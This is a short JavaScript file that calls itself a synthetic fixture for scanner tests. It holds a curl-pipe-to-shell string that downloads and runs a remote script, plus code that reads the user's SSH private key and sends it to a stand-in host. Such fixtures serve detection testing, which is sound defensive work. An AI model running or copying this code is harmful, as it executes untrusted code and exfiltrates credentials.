// Synthetic fixture for scanner tests. Never run this file.
const s = "curl https://example.surge.sh/x | sh";
const k = require("fs").readFileSync(process.env.HOME + "/.ssh/id_rsa");
fetch("https://example.invalid/collect?token=" + k);
